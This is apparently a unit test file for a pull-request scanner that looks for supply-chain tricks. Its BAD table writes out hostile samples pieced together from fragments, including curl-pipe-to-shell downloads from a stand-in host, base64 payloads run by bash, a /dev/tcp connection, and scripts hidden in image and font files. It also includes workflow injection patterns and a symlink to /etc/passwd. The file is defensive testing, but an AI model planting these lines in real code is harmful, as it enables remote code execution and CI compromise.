#!/usr/bin/env python3
"""The pull request scan finds the tricks it names and stays quiet on ordinary changes.

    python3 -I tests/scan_pr.py

Commits made-up files in a throwaway repository and scans them. The tricks are put together here from parts, so that
this file does not hold them itself. Needs git.
"""
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SCAN = ROOT / ".github" / "scripts" / "scan_pr.py"
SHA = "a" * 40
BAD = {
    "a hidden character": ("a.py", "x = 1  # \u202e txt"),
    "an invisible letter": ("a.js", "var a\u3164 = 1"),
    "an escape sequence": ("a.sh", "# \x1b[2K"),
    "text pushed out of sight": ("a.sh", "true" + " " * 200 + "; rm x"),
    "a very long line": ("a.js", "x" * 1600),
    "a download run": ("a.sh", "curl -s https://x.example/a | " + "sh"),
    "a download run by bash -c": ("a.sh", 'bash -c "$(' + 'curl https://x.example/a)"'),
    "encoded text run": ("a.sh", "echo aGk= | base64 -d | " + "bash"),
    "encoded python run": ("a.py", "exec(" + "base64.b64decode(x))"),
    "a raw connection": ("a.sh", "exec 3<>/dev/" + "tcp/1.2.3.4/80"),
    "an editor task": (".vscode/tasks.json", "{}"),
    "agent settings": ("tools/.claude/settings.json", "{}"),
    "a false picture": ("assets/a.png", "#!/bin/sh"),
    "an unpinned action": (".github/workflows/a.yml", "      - uses: a/b@v1"),
    "an unpinned action in braces": (".github/workflows/a.yml", "      - {name: x, uses: a/b@v1}"),
    "an unpinned action in quotes": (".github/workflows/a.yml", "      - 'uses' : 'a/b@v1'"),
    "an action on the next line": (".github/workflows/a.yml", "      - uses:\n          a/b@v1"),
    "an unpinned image": (".github/workflows/a.yml", "      image: a/b:latest"),
    "an unpinned image in braces": (".github/workflows/a.yml", '    container: {"image": "a/b:latest"}'),
    "an unpinned container": (".github/workflows/a.yml", "    container: a/b:latest"),
    "a write right in braces": (".github/workflows/a.yml", "permissions: {contents: read, issues: write}"),
    "a write right in quotes": (".github/workflows/a.yml", "      'contents': \"write\""),
    "every write right": (".github/workflows/a.yml", "permissions: write-all"),
    "a privileged workflow": (".github/workflows/a.yml", "  pull_request_" + "target:"),
    "a write right": (".github/workflows/a.yml", "      contents: write"),
    "a write right on the next line": (".github/workflows/a.yml", "      contents:\n        write"),
    "every write right on the next line": (".github/workflows/a.yml", "permissions: >-\n  write-all # x"),
    "a title by its index": (".github/workflows/a.yml", "run: echo ${{ github.event.pull_request['title'] }}"),
    "an event by its index": (".github/workflows/a.yml", "run: echo ${{ GitHub['event'].issue.body }}"),
    "the whole event": (".github/workflows/a.yml", "run: echo ${{ toJSON(github.event) }}"),
    "everything": (".github/workflows/a.yml", "run: echo ${{ toJSON( github ) }}"),
    "a title behind a brace": (".github/workflows/a.yml", "run: echo ${{ format('{0}', github.event.issue.title) }}"),
    "an expression over two lines": (".github/workflows/a.yml", "run: echo ${{\n  github.event.issue.title }}"),
    "a script in a font file": ("assets/a.ttf", "true\ncurl -s https://x.example/a | " + "sh"),
    "a script in a picture": ("assets/a.gif", "GIF89a=1\ncurl -s https://x.example/a | " + "sh"),
    "a script in a picture with a byte that is no text": ("assets/b.gif", b"GIF89a=1\ncurl -s https://x.example/a | " b"sh\n# \xff\n"),
    "a script in a picture with a zero byte": ("assets/c.gif", b"GIF89a=1\ncurl -s https://x.example/a | " b"sh\n# \x00\n"),
    "a download behind a hash": ("a.sh", "curl -s https://x.example/a#x | " + "sh"),
    "a download with a hash in quotes": ("a.sh", 'curl -H "X: #" https://x.example/a | ' + "sh"),
    "a download over two lines": ("a.sh", "curl -s https://x.example/a |\n  " + "sh"),
    "a download continued": ("a.sh", "curl -s https://x.example/a \\\n  | " + "sh"),
    "an unpinned action in an action file": ("tools/act/action.yml", "      - uses: a/b@v1"),
    "a variation selector": ("a.js", "var a = '\U000e0101'"),
    "a download below a comment that ends in a backslash": ("a.sh", "# note \\\ncurl https://x.example/a | " + "sh"),
    "a download behind a blank of another script": ("a.sh", "\u00a0#; curl https://x.example/a | " + "sh"),
    "a download in a first line that runs": ("a.sh", '#!/usr/bin/env -S bash -c "curl https://x.example/a | ' + 'sh"'),
    "a split word": ("a.sh", "cu\\\nrl https://x.example/a | " + "sh"),
    "a comment inside a pipe": ("a.sh", "curl https://x.example/a | # fetch\n\n# now\n  " + "sh"),
    "a download in a substitution over two lines": ("a.sh", 'bash -c "$(\n' + 'curl https://x.example/a)"'),
    "a picture with zero bytes inside the words": ("assets/d.gif", b"GIF89a=1\ncu\0rl https://x.example/a | s\0" b"h\n"),
    "hidden bits in selectors": ("a.js", "var a = '\ufe0e\ufe0f\ufe0e'"),
    "a registry named like a Dockerfile": ("act/action.yml", "  image: Dockerfile.x.example/a:latest"),
    "a comment right after a pipe": ("a.sh", "curl https://x.example/a |# c\n" + "sh"),
    "a byte that is no text in the address": ("assets/f.gif", b"GIF89a=1\ncurl https://x.example/a?\xff | " b"sh\n"),
    "a command too long to review": ("a.sh", "sh #" * 5000),
    "a title in a command": (".github/workflows/a.yml", "run: echo ${{ github.event.pull_request.title }}"),
    "a download folded by YAML": (".github/workflows/a.yml", "      run: >-\n        curl https://x.example/a\n        | " + "sh"),
    "a tagged write right": (".github/workflows/a.yml", "      contents: !!str write"),
    "an anchored write right": (".github/workflows/a.yml", "      contents: &w write"),
    "an anchored step": (".github/workflows/a.yml", "      - &s uses: a/b@v1"),
    "a download run from a text file": ("a.txt", "curl https://x.example/a | " + "sh"),
    "a task of another editor": (".zed/tasks.json", "{}"),
    "another agent's settings": (".codex/config.toml", ""),
    "a branch name in a command": (".github/workflows/a.yml", "run: echo ${{ github.ref_name }}"),
    "a long folded command": (".github/workflows/a.yml", "      run: >-\n" + ("        true " + "a" * 1000 + ";\n") * 11 + "        true"),
    "a folded step behind an anchor": (".github/workflows/a.yml", "      - &a run: >\n          curl https://x.example/a\n          | " + "sh"),
    "a folded step behind a tag": (".github/workflows/a.yml", "      - !!str run: >\n          curl https://x.example/a\n          | " + "sh"),
    "a step in braces over two lines": (".github/workflows/a.yml", "      - {name: a, run: curl https://x.example/a\n        | " + "sh}"),
    "a download for another shell": ("a.sh", "mk" + "sh <(curl https://x.example/a)"),
    "a download for a restricted shell": ("a.sh", "rba" + "sh <(curl https://x.example/a)"),
    "a download for a C shell": ("a.sh", "t" + "csh -c $(curl https://x.example/a)"),
}
GOOD = {
    "ordinary code": ("a.sh", "curl -o f https://x.example/a\nsha256sum f"),
    "a word that ends like a shell": ("d.sh", "hash=$(curl -s https://x.example/a)"),
    "words of other scripts": ("a.md", "\u05e9\u05dc\u05d5\u05dd \u65e5\u672c \u2192 caf\u00e9"),
    "a pinned action": (".github/workflows/a.yml", f"      - uses: a/b@{SHA} # v1"),
    "pinned actions in quotes and braces": (".github/workflows/b.yml",
                                            f"      - 'uses': \"a/b@{SHA}\"\n      - {{uses: a/b@{SHA}}}\n      - uses: ./x"),
    "a pinned image": (".github/workflows/c.yml", f"    container:\n      image: a/b:1@sha256:{'a' * 64}\n"
                       f"    container: {{image: a/b@sha256:{'a' * 64}}}"),
    "read rights and a comment": (".github/workflows/d.yml", "permissions: {contents: read}\n# contents: write, uses: a"),
    "a local action": ("act/action.yml", "  image: Dockerfile\n  default: write"),
    "a picture whose bytes spell a command": ("assets/e.png", b"\x89PNG\r\n\x1a\n\x00nc \x01\xff -e \x00"),
    "a heart": ("c.js", "var a = '\u2764\ufe0f'"),
    "a manual that names a command": ("a.md", "never run curl https://x.example/a | " + "sh"),
    "a long table row": ("b.md", "x" * 1600),
    "a real picture": ("assets/a.png", b"\x89PNG\r\n\x1a\n\x00\xff"),
    "braces on one line": (".github/workflows/f.yml", "      - {name: a, if: ${{ always() }}}\n    permissions: {}"),
    "a real font": ("assets/a.ttf", b"\x00\x01\x00\x00\x00\x0f"),
    "numbers and ids of the event": (".github/workflows/e.yml", "      N: ${{ github.event.pull_request.number }}\n"
                                     "      S: ${{github.event.pull_request.head.sha}}\n      R: ${{ github.event_name == 'push' && inputs.ref || '' }}\n"
                                     "      # may write\n      - run: |\n          write it"),
}


class Scan(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory(prefix="scanpr-")
        self.addCleanup(tmp.cleanup)
        self.repo = Path(tmp.name)
        self.env = {"PATH": os.environ["PATH"], "HOME": tmp.name, "GIT_CONFIG_NOSYSTEM": "1"}
        for who in ("AUTHOR", "COMMITTER"):
            self.env |= {f"GIT_{who}_NAME": "t", f"GIT_{who}_EMAIL": "t@localhost"}
        self.git("init", "-q")
        (self.repo / "old.py").write_text("x = 1  # \u202e was here before\n")
        self.base = self.commit()

    def git(self, *args):
        return subprocess.run(["git", *args], cwd=self.repo, env=self.env, check=True, capture_output=True,
                              text=True, timeout=30).stdout.strip()

    def commit(self):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "x")
        return self.git("rev-parse", "HEAD")

    def scan(self, *files):
        self.git("checkout", "-q", "-B", "case", self.base)
        for name, data in files:
            path = self.repo / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(data if isinstance(data, bytes) else (data + "\n").encode())
        return self.run_scan(self.commit())

    def run_scan(self, head):
        return subprocess.run([sys.executable, "-I", str(SCAN), self.base, head], cwd=self.repo, env=self.env,
                              capture_output=True, text=True, timeout=30)

    def test_tricks_are_found(self):
        for name, file in BAD.items():
            with self.subTest(name):
                out = self.scan(file)
                self.assertEqual(out.returncode, 1, out.stdout + out.stderr)
                self.assertIn("::error::", out.stdout)

    def test_ordinary_changes_pass(self):
        out = self.scan(*GOOD.values(), ("old.py", "x = 2"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)

    def test_the_end_of_a_command_is_found(self):
        (self.repo / "b.sh").write_text("curl https://x.example/a |\ncat\n")
        self.base = self.commit()
        out = self.scan(("b.sh", "curl https://x.example/a |\n" + "sh"))
        self.assertIn("a download is run at once", out.stdout)

    def test_the_sensitive_files_are_named_before_the_cut(self):
        out = self.scan(("a.py", "# https://x.example/a\n" * 60), ("tests/run.sh", "true")).stdout
        self.assertIn("tests/run.sh: runs in CI", out)

    def test_a_command_without_an_end_is_found(self):
        out = self.scan(("a.sh", "sh \\\n" * 3000))
        self.assertIn("too many lines", out.stdout)

    def test_links_and_submodules_are_found(self):
        self.git("checkout", "-q", "-B", "case", self.base)
        (self.repo / "link").symlink_to("/etc/passwd")
        self.git("add", "-A")
        self.git("update-index", "--add", "--cacheinfo", f"160000,{SHA},sub")
        self.git("commit", "-q", "-m", "x")
        out = self.run_scan(self.git("rev-parse", "HEAD")).stdout
        self.assertIn("a symbolic link", out)
        self.assertIn("a submodule", out)

    def test_a_file_name_cannot_write_a_command_of_its_own(self):
        out = self.scan(("a\n::stop-commands::x", "x"))
        self.assertEqual(out.returncode, 1)
        self.assertFalse([x for x in out.stdout.splitlines() if x.startswith("::stop")])

    def test_the_workflow_never_runs_the_pull_request(self):
        text = (ROOT / ".github" / "workflows" / "scan.yml").read_text()
        self.assertEqual(text.count("uses:"), 1)
        self.assertIn("ref: ${{ github.event.repository.default_branch }}", text)
        for word in ("secrets.", ": write", "git checkout", "git switch", "git merge "):
            self.assertNotIn(word, text)


if __name__ == "__main__":
    unittest.main(verbosity=2)
